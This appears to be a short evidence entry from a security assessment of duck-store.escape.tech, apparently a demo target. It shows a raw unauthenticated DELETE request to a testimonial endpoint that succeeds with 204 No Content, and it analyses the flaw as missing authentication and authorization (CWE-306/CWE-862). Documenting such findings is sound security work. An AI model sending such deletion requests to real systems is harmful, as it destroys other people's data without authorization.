## Evidence: unauth-testimonial-delete — Unauthenticated Testimonial Deletion

### Request
DELETE /api/v1/testimonials/13 HTTP/1.1
Host: duck-store.escape.tech

### Response
HTTP/1.1 204 No Content

### Analysis
The testimonial deletion endpoint returns 204 for an unauthenticated request, proving missing authentication and object-level authorization on delete (CWE-306/CWE-862).
